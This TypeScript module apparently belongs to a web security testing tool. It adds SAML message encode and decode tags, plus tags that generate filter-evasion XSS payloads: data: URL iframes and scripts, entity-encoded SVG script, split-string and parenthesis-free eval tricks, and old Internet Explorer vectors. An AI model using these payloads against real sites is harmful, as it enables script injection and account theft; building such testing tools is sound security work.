import { deflateSync } from "fflate";

import {
  base64Decode,
  base64Encode,
  type Bin,
  binToBytes,
  bytesToBin,
} from "../bytes";

import { codeUnits, hex, onText, tagsFor } from "./define";
import { html5Entities, urlDecode } from "./encode";
import { inflate } from "./text";

const enc = tagsFor("Encode");
enc.add(
  "saml",
  "Encode XML for a SAMLRequest or SAMLResponse URL parameter (deflate, Base64, URL encode)",
  (s) =>
    encodeURIComponent(base64Encode(bytesToBin(deflateSync(binToBytes(s))))),
  { example: "<@saml><samlp:AuthnRequest/></@saml>" },
);

const dec = tagsFor("Decode");
dec.add(
  "d_saml",
  "Read a SAML message copied from a URL or a form, URL encoded or not",
  (s): Bin => {
    // A + in a URL is part of the Base64, whether or not it was encoded.
    const data = base64Decode(urlDecode(s, false).replace(/ /g, "+"));
    // Form posts are not compressed.
    if (/^\s*</.test(data)) return data;
    try {
      return bytesToBin(inflate(binToBytes(data)));
    } catch {
      throw new Error("input is not a SAML message");
    }
  },
  { example: "<@d_saml>s0m0y8i00U%2B0AwA%3D</@d_saml>" },
);

const xss = tagsFor("XSS");
const js = (name: string) => ({ example: `<@${name}>alert(1)</@${name}>` });
xss.add(
  "iframe_data_url",
  "iframe that loads HTML from a data: URL",
  (s) => `<iframe src=data:text/html;base64,${base64Encode(s)}>`,
  { example: "<@iframe_data_url><b>hi</b></@iframe_data_url>" },
);
xss.add(
  "iframe_src_doc",
  "iframe with HTML in srcdoc",
  (s, args, ctx, given) =>
    `<iframe srcdoc=${html5Entities(s, args, ctx, given)}></iframe>`,
  { example: "<@iframe_src_doc><b>hi</b></@iframe_src_doc>" },
);
xss.add(
  "script_data",
  "script that loads JavaScript from a data: URL",
  (s) => `<script src=data:;base64,${base64Encode(s)}></script>`,
  js("script_data"),
);
xss.add(
  "uppercase_script",
  "JavaScript in upper-case SVG tags, for filters that change case",
  onText(
    (t) =>
      `<SVG><SCRIPT>${Array.from(t, (c) => `&#${c.codePointAt(0)};`).join("")}</SCRIPT></SVG>`,
  ),
  js("uppercase_script"),
);
xss.add(
  "template_eval",
  "eval() with the JavaScript split by ${[]} in a template string",
  onText(
    (t) =>
      `eval(\`${Array.from(t, (c) => `${/[`\\$]/.test(c) ? `\\${c}` : c}\${[]}`).join("")}\`)`,
  ),
  js("template_eval"),
);
xss.add(
  "throw_eval",
  "Run JavaScript without parentheses, using onerror and throw",
  onText(
    (t) =>
      `window.onerror=eval;throw'=${codeUnits(t)
        .map((c) => {
          const char = String.fromCharCode(c);
          if (/[A-Za-z0-9]/.test(char)) return char;
          return c < 256
            ? `\\x${hex(c, 2).toUpperCase()}`
            : `\\u${hex(c, 4).toUpperCase()}`;
        })
        .join("")}'`,
  ),
  js("throw_eval"),
);
xss.add(
  "css_expression",
  "CSS expression() (old Internet Explorer)",
  (s) => `xss:expression(open(${s}))`,
  js("css_expression"),
);
xss.add(
  "behavior",
  "HTML component behaviour (old Internet Explorer)",
  (s) => `<PUBLIC:ATTACH EVENT=onload ONEVENT=${s} FOR=window />`,
  js("behavior"),
);
xss.add(
  "datasrc",
  "XML data island (old Internet Explorer)",
  (s) =>
    `<xml ID=xss><x><B>&lt;IMG src=1 onerror=${s}&gt;</B></x></xml><SPAN DATASRC=#xss DATAFLD=B DATAFORMATAS=HTML></SPAN>`,
  js("datasrc"),
);

export const webTags = [...enc.tags, ...dec.tags, ...xss.tags];
